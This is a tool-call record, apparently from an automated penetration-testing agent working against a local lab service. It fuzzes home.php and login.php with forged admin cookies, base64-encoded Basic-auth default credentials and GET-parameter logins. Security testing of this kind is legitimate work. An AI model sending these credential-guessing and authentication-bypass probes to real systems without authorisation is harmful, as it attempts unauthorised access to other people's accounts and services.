# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"home_more_cookies","params":{"fuzztag":true,"max-body-size":200,"max-requests":20,"packet":"GET /home.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nCookie: {{params(c)}}\r\nUser-Agent: probe\r\nConnection: close\r\n\r\n","redirect-times":0,"timeout":10,"variables":{"c":["auth_user=admin","authuser=admin","logged_user=admin","session_user=admin","admin_user=admin","user_id=1","uid=1","login_user=admin","is_logged_in=1","isadmin=1","access=1","token=admin","key=admin","login=admin","adminuser=admin","user=1","username=admin; password=admin","PHPSESSID=1","sess=admin","logged=1"]}},"reason":"扩展 Cookie 名称字典测试 home.php 认证机制","tool_name":"do_http_request"},{"identifier":"home_basic_auth","params":{"fuzztag":true,"max-body-size":200,"max-requests":6,"packet":"GET /home.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nAuthorization: Basic {{params(a)}}\r\nUser-Agent: probe\r\nConnection: close\r\n\r\n","redirect-times":0,"timeout":10,"variables":{"a":["YWRtaW46YWRtaW4=","YWRtaW46cGFzc3dvcmQ=","YWRtaW46eGJvdw=="]}},"reason":"测试 home.php 是否使用 HTTP Basic 认证","tool_name":"do_http_request"},{"identifier":"login_get_creds","params":{"fuzztag":true,"max-body-size":300,"max-requests":4,"packet":"GET /login.php?{{params(q)}} HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nUser-Agent: probe\r\nConnection: close\r\n\r\n","redirect-times":0,"timeout":10,"variables":{"q":["username=admin\u0026password=admin","username=admin\u0026password=x","user=admin\u0026pass=admin","username=test\u0026password=test"]}},"reason":"测试 login.php 是否也用 GET 参数处理登录","tool_name":"do_http_request"}],"identifier":"auth_mechanism_probe"}
```

